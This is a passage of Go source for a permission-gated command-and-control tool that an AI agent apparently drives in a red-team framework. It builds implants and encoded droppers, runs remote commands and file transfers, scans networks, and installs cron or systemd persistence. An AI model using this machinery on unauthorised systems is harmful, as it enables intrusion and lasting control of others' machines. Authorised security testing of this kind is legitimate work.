package c2

import "exocomp/schemas"
import "exocomp/types"
import utils_c2 "exocomp/utils/c2"
import utils_capabilities "exocomp/utils/capabilities"
import utils_chat "exocomp/utils/chat"
import utils_findings "exocomp/utils/findings"
import utils_http "exocomp/utils/http"
import utils_samples "exocomp/utils/samples"
import "bytes"
import "compress/gzip"
import "encoding/base64"
import "encoding/json"
import "fmt"
import "net/url"
import "os"
import "os/exec"
import "path/filepath"
import "slices"
import "strings"
import "sync"
import "time"

const (
	c2MaxDropperBytes    = 4 * 1024 * 1024
	c2DefaultWaitSeconds = 30
)

type C2 struct {
	Methods      []string
	Playground   string
	Sandbox      string
	AgentName    string
	Capabilities *utils_capabilities.Set
	mutex        *sync.RWMutex
	client       *utils_c2.Client
}

func NewC2(methods []string, playground string, sandbox string, agent_name string, capabilities *utils_capabilities.Set) *C2 {

	return &C2{
		Methods:      methods,
		Playground:   playground,
		Sandbox:      sandbox,
		AgentName:    agent_name,
		Capabilities: capabilities,
		mutex:        &sync.RWMutex{},
	}

}

func (tool *C2) Name() string {
	return "c2"
}

func (tool *C2) HasMethod(method string) bool {
	return slices.Contains(tool.Methods, method) == true
}

func (tool *C2) GetContent(id string) (any, error) {
	return tool.Snapshot()
}

func (tool *C2) GetContentIdentifiers() []string {
	return []string{"c2"}
}

func (tool *C2) Schemas() []schemas.Tool {

	result := make([]schemas.Tool, 0)

	for _, method := range tool.Methods {

		for _, schema := range C2Schema {

			if schema.Function.Name == fmt.Sprintf("%s.%s", tool.Name(), method) {
				result = append(result, schema)
			}

		}

	}

	return result

}

func (tool *C2) Destroy() {

	if tool.client != nil && tool.mutex != nil {

		tool.mutex.Lock()
		tool.client = nil
		tool.mutex.Unlock()

	}

}

func (tool *C2) ensureClient() (*utils_c2.Client, error) {

	if tool.client == nil {

		client, err0 := utils_c2.NewClient(tool.Playground)

		if err0 == nil {

			tool.client = client
			return client, nil

		} else {
			return nil, fmt.Errorf("c2.Client: %s", err0.Error())
		}

	} else {
		return tool.client, nil
	}

}

func (tool *C2) Call(method string, arguments map[string]any) (string, error) {

	if tool.HasMethod(method) == false {
		return "", fmt.Errorf("c2.%s: Method not allowed.", method)
	} else {

		parsed := utils_chat.Arguments(arguments)

		switch method {

		case "Status":
			value, err := tool.Status()
			return tool.callJSON(method, value, err)

		case "StartListener":
			value, err := tool.StartListener(parsed)
			return tool.callJSON(method, value, err)

		case "StopListener":
			value, err := tool.StopListener(parsed)
			return tool.callJSON(method, value, err)

		case "ListListeners":
			value, err := tool.ListListeners()
			return tool.callJSON(method, value, err)

		case "BuildImplant":
			value, err := tool.BuildImplant(parsed)
			return tool.callJSON(method, value, err)

		case "BuildDropper":
			value, err := tool.BuildDropper(parsed)
			return tool.callJSON(method, value, err)

		case "ListImplants":
			value, err := tool.ListImplants(parsed)
			return tool.callJSON(method, value, err)

		case "GetImplant":
			value, err := tool.GetImplant(parsed)
			return tool.callJSON(method, value, err)

		case "ListTasks":
			value, err := tool.ListTasks()
			return tool.callJSON(method, value, err)

		case "GetTask":
			value, err := tool.GetTask(parsed)
			return tool.callJSON(method, value, err)

		case "WaitTask":
			value, err := tool.WaitTask(parsed)
			return tool.callJSON(method, value, err)

		case "CancelTask":
			value, err := tool.CancelTask(parsed)
			return tool.callJSON(method, value, err)

		case "Exec":
			value, err := tool.Exec(parsed)
			return tool.callJSON(method, value, err)

		case "ListFiles":
			value, err := tool.ListFiles(parsed)
			return tool.callJSON(method, value, err)

		case "StatFile":
			value, err := tool.StatFile(parsed)
			return tool.callJSON(method, value, err)

		case "UploadFile":
			value, err := tool.UploadFile(parsed)
			return tool.callJSON(method, value, err)

		case "DownloadFile":
			value, err := tool.DownloadFile(parsed)
			return tool.callJSON(method, value, err)

		case "NetInfo":
			value, err := tool.NetInfo(parsed)
			return tool.callJSON(method, value, err)

		case "NetProcesses":
			value, err := tool.NetProcesses(parsed)
			return tool.callJSON(method, value, err)

		case "NetScan":
			value, err := tool.NetScan(parsed)
			return tool.callJSON(method, value, err)

		case "ProxyRequest":
			value, err := tool.ProxyRequest(parsed)
			return tool.callJSON(method, value, err)

		case "Persist":
			value, err := tool.Persist(parsed)
			return tool.callJSON(method, value, err)

		case "ListPersistence":
			value, err := tool.ListPersistence()
			return tool.callJSON(method, value, err)

		case "RemovePersistence":
			value, err := tool.RemovePersistence(parsed)
			return tool.callJSON(method, value, err)

		case "Cleanup":
			value, err := tool.Cleanup(parsed)
			return tool.callJSON(method, value, err)

		case "ListAudit":
			value, err := tool.ListAudit()
			return tool.callJSON(method, value, err)

		default:
			return "", fmt.Errorf("c2.%s: Invalid method.", method)

		}

	}
}

func (tool *C2) callJSON(method string, value any, err error) (string, error) {

	if err == nil {

		buffer, err_json := json.MarshalIndent(value, "", "\t")

		if err_json == nil {
			return fmt.Sprintf("c2.%s: %s", method, string(buffer)), nil
		} else {
			return "", fmt.Errorf("c2.%s: Cannot serialize result.", method)
		}

	} else {
		return "", fmt.Errorf("c2.%s: %s", method, err.Error())
	}

}

func (tool *C2) hasAnyOperate() bool {

	if tool.Capabilities != nil {

		for _, capability := range tool.Capabilities.List() {

			if capability.Type == types.CapabilityC2Operate {
				return true
			}

		}

	}

	return false

}

func (tool *C2) requireOperate(asset_id string) error {

	if types.IsAssetID(asset_id) == false {
		return fmt.Errorf("c2.C2: Invalid asset ID.")
	} else {

		if tool.Capabilities == nil || tool.Capabilities.HasC2Operate(asset_id) == false {
			return fmt.Errorf("c2.C2: Missing c2.Operate permission for asset \"%s\".", asset_id)
		} else {

			return nil

		}
	}
}

func (tool *C2) requirePersist(asset_id string) error {

	if types.IsAssetID(asset_id) == false {
		return fmt.Errorf("c2.C2: Invalid asset ID.")
	} else {

		if tool.Capabilities == nil || tool.Capabilities.HasC2Persist(asset_id) == false {
			return fmt.Errorf("c2.C2: Missing c2.Persist permission for asset \"%s\".", asset_id)
		} else {

			return nil

		}
	}
}

func (tool *C2) findAsset(asset_id string) (types.Asset, error) {

	assets, err0 := utils_findings.ReadAssetsIndex(tool.Playground)

	if err0 == nil {

		for _, asset := range assets {

			if asset.ID == asset_id {
				return asset, nil
			}

		}

		return types.Asset{}, fmt.Errorf("c2.C2: Asset \"%s\" does not exist.", asset_id)

	} else {
		return types.Asset{}, fmt.Errorf("c2.C2: Cannot read asset inventory.")
	}

}

func (tool *C2) assetHosts(asset types.Asset) []string {

	result := make([]string, 0)
	candidates := []string{asset.Domain, asset.IP, asset.Value}

	if asset.URL != "" {

		if parsed, err0 := url.Parse(asset.URL); err0 == nil {
			candidates = append(candidates, parsed.Hostname())
		}

	}

	for _, candidate := range candidates {

		candidate = strings.TrimSpace(candidate)

		if candidate != "" {
			result = append(result, candidate)
		}

	}

	return slices.Compact(result)

}

func (tool *C2) canLateralAsset(asset_id string) error {

	asset, err0 := tool.findAsset(asset_id)

	if err0 == nil {

		for _, host := range tool.assetHosts(asset) {

			if tool.Capabilities != nil && tool.Capabilities.CanLateral(host) == true {
				return nil
			}

		}

		return fmt.Errorf("c2.C2: Missing network.Lateral permission for asset \"%s\".", asset_id)

	} else {
		return err0
	}

}

func (tool *C2) Status() (map[string]any, error) {

	if tool.hasAnyOperate() == false {
		return nil, fmt.Errorf("c2.C2: Missing c2.Operate permission.")
	} else {

		client, err0 := tool.ensureClient()

		if err0 == nil {
			return client.Status()
		} else {
			return nil, err0
		}

	}
}

func (tool *C2) Snapshot() (map[string]any, error) {

	client, err0 := tool.ensureClient()

	if err0 == nil {

		status, _ := client.Status()
		implants, _ := client.ListImplants()
		tasks, _ := client.ListTasks()
		listeners, _ := client.ListListeners()
		audit, _ := client.ListAudit()
		persistence, _ := client.ListPersistence()

		return map[string]any{
			"status":      status,
			"implants":    implants,
			"tasks":       tasks,
			"listeners":   listeners,
			"audit":       audit,
			"persistence": persistence,
		}, nil

	} else {
		return map[string]any{
			"status":      map[string]any{"available": false},
			"implants":    []types.C2Implant{},
			"tasks":       []types.C2Task{},
			"listeners":   []types.C2Listener{},
			"audit":       []types.C2AuditEvent{},
			"persistence": []types.C2PersistenceEntry{},
		}, nil
	}

}

func (tool *C2) StartListener(arguments utils_chat.Arguments) (types.C2Listener, error) {

	if tool.hasAnyOperate() == false {
		return types.C2Listener{}, fmt.Errorf("c2.C2: Missing c2.Operate permission.")
	} else {

		transport, _ := arguments.String("transport")
		bind, _ := arguments.String("bind")
		port, _ := arguments.Int("port")
		path, _ := arguments.String("path")
		domain, _ := arguments.String("domain")
		acme, _ := arguments.Bool("acme")
		acme_email, _ := arguments.String("acme_email")
		acme_staging, _ := arguments.Bool("acme_staging")
		cert_file, _ := arguments.String("cert_file")
		key_file, _ := arguments.String("key_file")
		name, _ := arguments.String("name")

		if transport == "" {
			transport = "https"
		}

		client, err0 := tool.ensureClient()

		if err0 == nil {

			listener := types.C2Listener{
				Name:        name,
				Transport:   transport,
				Bind:        bind,
				Port:        port,
				Path:        path,
				Domain:      domain,
				ACME:        acme,
				ACMEEmail:   acme_email,
				ACMEStaging: acme_staging,
				CertFile:    cert_file,
				KeyFile:     key_file,
			}

			return client.StartListener(listener)

		} else {
			return types.C2Listener{}, err0
		}

	}
}

func (tool *C2) StopListener(arguments utils_chat.Arguments) (bool, error) {

	if tool.hasAnyOperate() == false {
		return false, fmt.Errorf("c2.C2: Missing c2.Operate permission.")
	} else {

		id, ok := arguments.String("id")

		if ok == true && id != "" {

			client, err0 := tool.ensureClient()

			if err0 == nil {

				err1 := client.StopListener(id)

				if err1 == nil {
					return true, nil
				} else {
					return false, err1
				}

			} else {
				return false, err0
			}

		} else {
			return false, fmt.Errorf("c2.C2: Invalid parameter \"id\" is not a non-empty string.")
		}

	}
}

func (tool *C2) ListListeners() ([]types.C2Listener, error) {

	if tool.hasAnyOperate() == false {
		return nil, fmt.Errorf("c2.C2: Missing c2.Operate permission.")
	} else {

		client, err0 := tool.ensureClient()

		if err0 == nil {
			return client.ListListeners()
		} else {
			return nil, err0
		}

	}
}

func (tool *C2) BuildImplant(arguments utils_chat.Arguments) (map[string]any, error) {

	asset_id, _ := arguments.String("asset_id")
	err0 := tool.requireOperate(asset_id)

	if err0 == nil {

		listener_id, _ := arguments.String("listener_id")
		target_os, _ := arguments.String("os")
		target_arch, _ := arguments.String("arch")
		label, _ := arguments.String("label")
		install_path, _ := arguments.String("install_path")
		name, _ := arguments.String("name")
		sleep_seconds, ok_sleep := arguments.Int("sleep_seconds")
		jitter_percent, ok_jitter := arguments.Int("jitter_percent")
		kill_date, _ := arguments.String("kill_date")

		if target_os == "" {
			target_os = "linux"
		}

		if target_arch == "" {
			target_arch = "amd64"
		}

		if ok_sleep == false || sleep_seconds < 1 {
			sleep_seconds = 5
		}

		if ok_jitter == false || jitter_percent < 0 {
			jitter_percent = 20
		}

		client, err1 := tool.ensureClient()

		if err1 == nil {

			implant, spec, listener, err2 := client.CreateImplant(asset_id, name, label, install_path, listener_id, "")

			if err2 == nil {

				config := map[string]any{
					"implant_id":        spec.ImplantID,
					"asset_id":          spec.AssetID,
					"token":             spec.Token,
					"server_public_key": spec.ServerPublicKey,
					"transport":         spec.Transport,
					"server_url":        listener.URL,
					"server_cert":       spec.ServerCert,
					"client_cert":       spec.ClientCert,
					"client_key":        spec.ClientKey,
					"ca_cert":           spec.CACert,
					"sleep_seconds":     sleep_seconds,
					"jitter_percent":    jitter_percent,
					"kill_date":         kill_date,
					"label":             label,
					"install_path":      install_path,
				}

				binary, err3 := tool.buildImplantBinary(target_os, target_arch, config)

				if err3 == nil {

					sample_id, artifact_id, sha256_value, size, err4 := tool.registerArtifact(types.SampleArtifactKindImplant, "implant-"+implant.ID, "C2 implant "+implant.ID, binary, asset_id)

					if err4 == nil {
						return map[string]any{
							"implant":     implant,
							"listener":    listener,
							"sample_id":   sample_id,
							"artifact_id": artifact_id,
							"sha256":      sha256_value,
							"size":        size,
							"os":          target_os,
							"arch":        target_arch,
						}, nil
					} else {
						return nil, err4
					}

				} else {
					return nil, err3
				}

			} else {
				return nil, err2
			}

		} else {
			return nil, err1
		}

	} else {
		return nil, err0
	}

}

func (tool *C2) findImplantModule() (string, error) {

	if configured := strings.TrimSpace(os.Getenv("EXOCOMP_IMPLANT_SOURCE")); configured != "" {

		if _, err0 := os.Stat(filepath.Join(configured, "cmds", "exocomp-implant", "main.go")); err0 == nil {
			return configured, nil
		}

	}

	dir, err0 := os.Getwd()

	if err0 == nil {

		for {

			candidate := filepath.Join(dir, "source", "cmds", "exocomp-implant", "main.go")

			if _, err_stat := os.Stat(candidate); err_stat == nil {
				return filepath.Join(dir, "source"), nil
			} else {

				parent := filepath.Dir(dir)

				if parent == dir {
					break
				} else {

					dir = parent

				}

			}

		}

	}

	return "", fmt.Errorf("c2.C2: Cannot locate implant source; set EXOCOMP_IMPLANT_SOURCE.")

}

func (tool *C2) buildImplantBinary(target_os string, target_arch string, config map[string]any) ([]byte, error) {

	allowed_os := []string{"linux", "freebsd", "openbsd", "netbsd"}
	allowed_arch := []string{"amd64", "arm64"}

	if slices.Contains(allowed_os, target_os) == false || slices.Contains(allowed_arch, target_arch) == false {
		return nil, fmt.Errorf("c2.C2: Unsupported implant target %s/%s.", target_os, target_arch)
	} else {

		module_dir, err0 := tool.findImplantModule()

		if err0 == nil {

			template_dir := filepath.Join(tool.Playground, ".exocomp", "c2", "templates")
			_ = os.MkdirAll(template_dir, 0700)
			template_path := filepath.Join(template_dir, fmt.Sprintf("implant-%s-%s", target_os, target_arch))

			if _, err_stat := os.Stat(template_path); err_stat != nil {

				temp_path := template_path + ".tmp"
				command := exec.Command("go", "build", "-trimpath", "-ldflags=-s -w", "-o", temp_path, "./cmds/exocomp-implant")
				command.Dir = module_dir
				command.Env = append(os.Environ(), "CGO_ENABLED=0", "GOOS="+target_os, "GOARCH="+target_arch)
				output, err_build := command.CombinedOutput()

				if err_build == nil {

					err_rename := os.Rename(temp_path, template_path)

					if err_rename != nil {
						return nil, fmt.Errorf("c2.C2: Cannot persist implant template.")
					}

				} else {

					_ = os.Remove(temp_path)
					return nil, fmt.Errorf("c2.C2: Cannot build implant template: %s", strings.TrimSpace(string(output)))

				}

			}

			template_bytes, err1 := os.ReadFile(template_path)

			if err1 == nil {

				config_bytes, err2 := json.Marshal(config)

				if err2 == nil {

					footer := make([]byte, 16)
					length := uint64(len(config_bytes))

					for index := 0; index < 8; index++ {
						footer[index] = byte(length >> (8 * uint(index)))
					}

					copy(footer[8:16], []byte("EXOC2CFG"))

					result := make([]byte, 0, len(template_bytes)+len(config_bytes)+16)
					result = append(result, template_bytes...)
					result = append(result, config_bytes...)
					result = append(result, footer...)
					return result, nil

				} else {
					return nil, fmt.Errorf("c2.C2: Cannot serialize implant configuration.")
				}

			} else {
				return nil, fmt.Errorf("c2.C2: Cannot read implant template.")
			}

		} else {
			return nil, err0
		}

	}

}

func (tool *C2) registerArtifact(kind types.SampleArtifactKind, filename string, title string, data []byte, asset_id string) (string, string, string, int64, error) {

	store := utils_samples.NewStore(tool.Playground)
	temp_file, err0 := os.CreateTemp(tool.Playground, ".c2-build-*")

	if err0 == nil {

		_, err_write := temp_file.Write(data)
		close_err := temp_file.Close()

		if err_write == nil && close_err == nil {

			sha256_value, size, err_import := store.ImportFile(temp_file.Name())
			_ = os.Remove(temp_file.Name())

			if err_import == nil {

				var result_id string
				var result_artifact string

				err_lock := store.WithLock(func() error {

					index, err_index := store.ReadIndex()

					if err_index == nil {

						for _, summary := range index {

							if summary.SHA256 == sha256_value {

								result_id = summary.ID
								return nil

							}

						}

						now := schemas.NewDatetime()
						sample_id := utils_samples.NewSampleID()
						artifact_id := utils_samples.NewSampleArtifactID()
						artifact := types.SampleArtifact{
							ID:          artifact_id,
							Kind:        kind,
							Title:       title,
							Filename:    filename,
							ContentType: utils_http.ContentTypeForPath(filename),
							SHA256:      sha256_value,
							Size:        size,
							Tags:        make([]string, 0),
							CreatedAt:   now,
						}

						asset_ids := make([]string, 0)

						if types.IsAssetID(asset_id) == true {
							asset_ids = append(asset_ids, asset_id)
						}

						sample := types.Sample{
							ID:                 sample_id,
							SHA256:             sha256_value,
							Size:               size,
							Filename:           filename,
							Format:             store.DetectFormat(sha256_value),
							Source:             "exocomp-c2",
							Classification:     "",
							Tags:               []string{"c2", string(kind)},
							AssetIDs:           asset_ids,
							FindingIDs:         make([]string, 0),
							OriginalArtifactID: artifact_id,
							Artifacts:          []types.SampleArtifact{artifact},
							Analysis: types.SampleAnalysis{
								Behaviors:      make([]types.SampleBehavior, 0),
								IOCs:           make([]types.SampleIOC, 0),
								TTPs:           make([]types.SampleTTP, 0),
								Configurations: make([]types.SampleConfiguration, 0),
								Exploits:       make([]types.SampleExploit, 0),
								Detections:     make([]types.SampleDetection, 0),
								Limitations:    make([]types.SampleLimitation, 0),
							},
							CreatedAt: now,
							UpdatedAt: now,
						}

						err_write_sample := store.WriteSample(sample)

						if err_write_sample == nil {

							index = append(index, store.Summarize(sample))
							err_write_index := store.WriteIndex(index)

							if err_write_index == nil {

								result_id = sample_id
								result_artifact = artifact_id
								return nil

							} else {
								return err_write_index
							}

						} else {
							return err_write_sample
						}

					} else {
						return err_index
					}

				})

				if err_lock == nil {
					return result_id, result_artifact, sha256_value, size, nil
				} else {
					return "", "", "", 0, fmt.Errorf("c2.RegisterArtifact: %s", err_lock.Error())
				}

			} else {
				return "", "", "", 0, fmt.Errorf("c2.RegisterArtifact: %s", err_import.Error())
			}

		} else {

			_ = os.Remove(temp_file.Name())
			return "", "", "", 0, fmt.Errorf("c2.RegisterArtifact: Cannot write temporary artifact.")

		}

	} else {
		return "", "", "", 0, fmt.Errorf("c2.RegisterArtifact: Cannot create temporary artifact.")
	}

}

func (tool *C2) BuildDropper(arguments utils_chat.Arguments) (map[string]any, error) {

	asset_id, _ := arguments.String("asset_id")
	err0 := tool.requireOperate(asset_id)

	if err0 == nil {
		err0 = tool.canLateralAsset(asset_id)
	}

	if err0 == nil {

		language, _ := arguments.String("language")
		language = strings.ToLower(strings.TrimSpace(language))

		if language != "php" && language != "python" && language != "bash" {
			return nil, fmt.Errorf("c2.C2: Unsupported dropper language \"%s\".", language)
		} else {

			sample_id, _ := arguments.String("implant_sample_id")
			target_path, _ := arguments.String("path")

			if target_path == "" {
				target_path = "/tmp/.exocomp-implant"
			}

			store := utils_samples.NewStore(tool.Playground)
			sample, err1 := store.ReadSample(sample_id)

			if err1 == nil {

				artifact_sha := ""

				for _, artifact := range sample.Artifacts {

					if artifact.Kind == types.SampleArtifactKindImplant || artifact.Kind == types.SampleArtifactKindOriginal {

						artifact_sha = artifact.SHA256
						break

					}

				}

				if artifact_sha != "" {

					implant_bytes, err2 := store.ReadObject(artifact_sha)

					if err2 == nil {

						var compressed bytes.Buffer
						gzip_writer := gzip.NewWriter(&compressed)
						_, _ = gzip_writer.Write(implant_bytes)
						_ = gzip_writer.Close()
						encoded := base64.StdEncoding.EncodeToString(compressed.Bytes())
						dropper := buildDropperScript(language, encoded, target_path)
						warning := ""

						if len(dropper) > c2MaxDropperBytes {
							warning = fmt.Sprintf("Dropper exceeds %d MiB (%d bytes).", c2MaxDropperBytes/(1024*1024), len(dropper))
						}

						filename := "dropper." + dropperExtension(language)
						dropper_sample_id, artifact_id, sha256_value, size, err3 := tool.registerArtifact(types.SampleArtifactKindDropper, filename, "C2 dropper "+language, []byte(dropper), asset_id)

						if err3 == nil {
							return map[string]any{
								"sample_id":         dropper_sample_id,
								"artifact_id":       artifact_id,
								"sha256":            sha256_value,
								"size":              size,
								"language":          language,
								"implant_sample_id": sample_id,
								"warning":           warning,
							}, nil
						} else {
							return nil, err3
						}

					} else {
						return nil, err2
					}

				} else {
					return nil, fmt.Errorf("c2.C2: Implant sample has no implant artifact.")
				}

			} else {
				return nil, err1
			}

		}

	} else {
		return nil, err0
	}

}

func (tool *C2) filteredImplants(implants []types.C2Implant) []types.C2Implant {

	result := make([]types.C2Implant, 0, len(implants))

	for _, implant := range implants {

		if tool.Capabilities != nil && tool.Capabilities.HasC2Operate(implant.AssetID) == true {
			result = append(result, implant)
		}

	}

	return result

}

func (tool *C2) ListImplants(arguments utils_chat.Arguments) ([]types.C2Implant, error) {

	if tool.hasAnyOperate() == false {
		return nil, fmt.Errorf("c2.C2: Missing c2.Operate permission.")
	} else {

		client, err0 := tool.ensureClient()

		if err0 == nil {

			implants, err1 := client.ListImplants()

			if err1 == nil {
				return tool.filteredImplants(implants), nil
			} else {
				return nil, err1
			}

		} else {
			return nil, err0
		}

	}
}

func (tool *C2) GetImplant(arguments utils_chat.Arguments) (types.C2Implant, error) {

	id, _ := arguments.String("id")
	implants, err0 := tool.ListImplants(arguments)

	if err0 == nil {

		for _, implant := range implants {

			if implant.ID == id {
				return implant, nil
			}

		}

		return types.C2Implant{}, fmt.Errorf("c2.C2: Implant \"%s\" does not exist.", id)

	} else {
		return types.C2Implant{}, err0
	}

}

func (tool *C2) ListTasks() ([]types.C2Task, error) {

	if tool.hasAnyOperate() == false {
		return nil, fmt.Errorf("c2.C2: Missing c2.Operate permission.")
	} else {

		client, err0 := tool.ensureClient()

		if err0 == nil {

			tasks, err1 := client.ListTasks()

			if err1 == nil {

				result := make([]types.C2Task, 0, len(tasks))

				for _, task := range tasks {

					if tool.Capabilities != nil && tool.Capabilities.HasC2Operate(task.AssetID) == true {
						result = append(result, task)
					}

				}

				return result, nil

			} else {
				return nil, err1
			}

		} else {
			return nil, err0
		}

	}
}

func (tool *C2) GetTask(arguments utils_chat.Arguments) (types.C2Task, error) {

	id, ok := arguments.String("id")

	if ok == true && id != "" {

		client, err0 := tool.ensureClient()

		if err0 == nil {

			task, err1 := client.GetTask(id)

			if err1 == nil {

				if tool.Capabilities == nil || tool.Capabilities.HasC2Operate(task.AssetID) == false {
					return types.C2Task{}, fmt.Errorf("c2.C2: Missing c2.Operate permission for asset \"%s\".", task.AssetID)
				} else {

					return task, nil

				}
			} else {
				return types.C2Task{}, err1
			}

		} else {
			return types.C2Task{}, err0
		}

	} else {
		return types.C2Task{}, fmt.Errorf("c2.C2: Invalid parameter \"id\" is not a non-empty string.")
	}

}

func (tool *C2) WaitTask(arguments utils_chat.Arguments) (types.C2Task, error) {

	id, ok := arguments.String("id")

	if ok == true && id != "" {

		wait_seconds, ok_wait := arguments.Int("timeout_seconds")

		if ok_wait == false || wait_seconds < 1 {
			wait_seconds = c2DefaultWaitSeconds
		}

		deadline := time.Now().Add(time.Duration(wait_seconds) * time.Second)

		for {

			task, err0 := tool.GetTask(arguments)

			if err0 == nil {

				if task.Status != "pending" && task.Status != "running" {
					return task, nil
				} else {

					if time.Now().After(deadline) == true {
						return task, nil
					} else {

						time.Sleep(250 * time.Millisecond)

					}
				}
			} else {
				return types.C2Task{}, err0
			}

		}

	} else {
		return types.C2Task{}, fmt.Errorf("c2.C2: Invalid parameter \"id\" is not a non-empty string.")
	}

}

func (tool *C2) CancelTask(arguments utils_chat.Arguments) (types.C2Task, error) {

	id, ok := arguments.String("id")

	if ok == true && id != "" {

		client, err0 := tool.ensureClient()

		if err0 == nil {

			task, err1 := client.GetTask(id)

			if err1 == nil {

				if tool.Capabilities == nil || tool.Capabilities.HasC2Operate(task.AssetID) == false {
					return types.C2Task{}, fmt.Errorf("c2.C2: Missing c2.Operate permission for asset \"%s\".", task.AssetID)
				} else {

					return client.CancelTask(id)

				}
			} else {
				return types.C2Task{}, err1
			}

		} else {
			return types.C2Task{}, err0
		}

	} else {
		return types.C2Task{}, fmt.Errorf("c2.C2: Invalid parameter \"id\" is not a non-empty string.")
	}

}

func (tool *C2) createTask(arguments utils_chat.Arguments, method string, additional map[string]any, wait_default int) (types.C2Task, error) {

	implant_id, _ := arguments.String("implant_id")

	if implant_id == "" {
		return types.C2Task{}, fmt.Errorf("c2.C2: Invalid parameter \"implant_id\" is not a non-empty string.")
	} else {

		client, err0 := tool.ensureClient()

		if err0 == nil {

			implants, err1 := client.ListImplants()

			if err1 == nil {

				found := false
				asset_id := ""

				for _, implant := range implants {

					if implant.ID == implant_id {

						found = true
						asset_id = implant.AssetID
						break

					}

				}

				if found == true {

					if tool.Capabilities == nil || tool.Capabilities.HasC2Operate(asset_id) == false {
						return types.C2Task{}, fmt.Errorf("c2.C2: Missing c2.Operate permission for asset \"%s\".", asset_id)
					} else {

						task_args := make(map[string]any)

						for key, value := range arguments {
							task_args[key] = value
						}

						delete(task_args, "implant_id")
						delete(task_args, "wait_seconds")

						for key, value := range additional {
							task_args[key] = value
						}

						task, err2 := client.CreateTask(implant_id, method, task_args, tool.AgentName)

						if err2 == nil {

							wait_seconds := wait_default

							if value, ok := arguments.Int("wait_seconds"); ok == true {
								wait_seconds = value
							}

							if wait_seconds <= 0 {
								return task, nil
							} else {

								waited, err_wait := tool.WaitTask(utils_chat.Arguments(map[string]any{"id": task.ID, "timeout_seconds": wait_seconds}))

								if err_wait == nil {
									return waited, nil
								} else {
									return task, nil
								}

							}

						} else {
							return types.C2Task{}, err2
						}

					}
				} else {
					return types.C2Task{}, fmt.Errorf("c2.C2: Implant \"%s\" does not exist.", implant_id)
				}

			} else {
				return types.C2Task{}, err1
			}

		} else {
			return types.C2Task{}, err0
		}

	}

}

func (tool *C2) Exec(arguments utils_chat.Arguments) (types.C2Task, error) {
	return tool.createTask(arguments, "exec", map[string]any{}, c2DefaultWaitSeconds)
}

func (tool *C2) ListFiles(arguments utils_chat.Arguments) (types.C2Task, error) {
	return tool.createTask(arguments, "list_files", map[string]any{}, c2DefaultWaitSeconds)
}

func (tool *C2) StatFile(arguments utils_chat.Arguments) (types.C2Task, error) {
	return tool.createTask(arguments, "stat_file", map[string]any{}, c2DefaultWaitSeconds)
}

func (tool *C2) UploadFile(arguments utils_chat.Arguments) (types.C2Task, error) {
	return tool.createTask(arguments, "write_file", map[string]any{}, c2DefaultWaitSeconds)
}

func (tool *C2) DownloadFile(arguments utils_chat.Arguments) (types.C2Task, error) {
	return tool.createTask(arguments, "read_file", map[string]any{}, c2DefaultWaitSeconds)
}

func (tool *C2) NetInfo(arguments utils_chat.Arguments) (types.C2Task, error) {
	return tool.createTask(arguments, "net_info", map[string]any{}, c2DefaultWaitSeconds)
}

func (tool *C2) NetProcesses(arguments utils_chat.Arguments) (types.C2Task, error) {
	return tool.createTask(arguments, "net_processes", map[string]any{}, c2DefaultWaitSeconds)
}

func (tool *C2) NetScan(arguments utils_chat.Arguments) (types.C2Task, error) {

	host, _ := arguments.String("host")

	if host == "" {
		return types.C2Task{}, fmt.Errorf("c2.C2: Invalid parameter \"host\" is not a non-empty string.")
	} else {

		if tool.Capabilities == nil || tool.Capabilities.CanLateral(host) == false {
			return types.C2Task{}, fmt.Errorf("c2.C2: Missing network.Lateral permission for \"%s\".", host)
		} else {

			return tool.createTask(arguments, "net_scan", map[string]any{}, c2DefaultWaitSeconds)

		}
	}

}

func (tool *C2) ProxyRequest(arguments utils_chat.Arguments) (types.C2Task, error) {

	target, _ := arguments.String("url")

	if parsed, err_parse := url.Parse(target); err_parse == nil && parsed.Hostname() != "" {

		if tool.Capabilities == nil || tool.Capabilities.CanLateral(parsed.Hostname()) == false {
			return types.C2Task{}, fmt.Errorf("c2.C2: Missing network.Lateral permission for \"%s\".", parsed.Hostname())
		}

	} else {
		return types.C2Task{}, fmt.Errorf("c2.C2: Invalid parameter \"url\" is not a valid URL.")
	}

	return tool.createTask(arguments, "proxy_request", map[string]any{}, c2DefaultWaitSeconds)

}

func (tool *C2) Persist(arguments utils_chat.Arguments) (types.C2Task, error) {

	implant_id, _ := arguments.String("implant_id")
	backend, _ := arguments.String("backend")

	if backend != "cron" && backend != "systemd" {
		return types.C2Task{}, fmt.Errorf("c2.C2: Unsupported persistence backend \"%s\"; use cron or systemd.", backend)
	} else {

		client, err0 := tool.ensureClient()

		if err0 == nil {

			implants, err1 := client.ListImplants()

			if err1 == nil {

				asset_id := ""

				for _, implant := range implants {

					if implant.ID == implant_id {

						asset_id = implant.AssetID
						break

					}

				}

				err_persist := tool.requirePersist(asset_id)

				if err_persist == nil {
					return tool.createTask(arguments, "persist_apply", map[string]any{}, c2DefaultWaitSeconds)
				} else {
					return types.C2Task{}, err_persist
				}

			} else {
				return types.C2Task{}, err1
			}

		} else {
			return types.C2Task{}, err0
		}

	}

}

func (tool *C2) ListPersistence() ([]types.C2PersistenceEntry, error) {

	if tool.hasAnyOperate() == false {
		return nil, fmt.Errorf("c2.C2: Missing c2.Operate permission.")
	} else {

		client, err0 := tool.ensureClient()

		if err0 == nil {

			entries, err1 := client.ListPersistence()

			if err1 == nil {

				result := make([]types.C2PersistenceEntry, 0, len(entries))

				for _, entry := range entries {

					if tool.Capabilities != nil && tool.Capabilities.HasC2Operate(entry.AssetID) == true {
						result = append(result, entry)
					}

				}

				return result, nil

			} else {
				return nil, err1
			}

		} else {
			return nil, err0
		}

	}
}

func (tool *C2) RemovePersistence(arguments utils_chat.Arguments) (types.C2Task, error) {

	return tool.cleanupImplant(arguments, false)

}

func (tool *C2) Cleanup(arguments utils_chat.Arguments) (types.C2Task, error) {

	return tool.cleanupImplant(arguments, true)

}

func (tool *C2) cleanupImplant(arguments utils_chat.Arguments, is_require_operate bool) (types.C2Task, error) {

	implant_id, _ := arguments.String("implant_id")
	client, err0 := tool.ensureClient()

	if err0 == nil {

		implants, err1 := client.ListImplants()

		if err1 == nil {

			asset_id := ""

			for _, implant := range implants {

				if implant.ID == implant_id {

					asset_id = implant.AssetID
					break

				}

			}

			err_cap := tool.requireOperate(asset_id)

			if err_cap == nil && is_require_operate == false {
				err_cap = tool.requirePersist(asset_id)
			}

			if err_cap == nil {

				entries, _ := client.ListPersistence()
				paths := make([]string, 0)

				for _, entry := range entries {

					if entry.ImplantID == implant_id && entry.Path != "" {
						paths = append(paths, entry.Path)
					}

				}

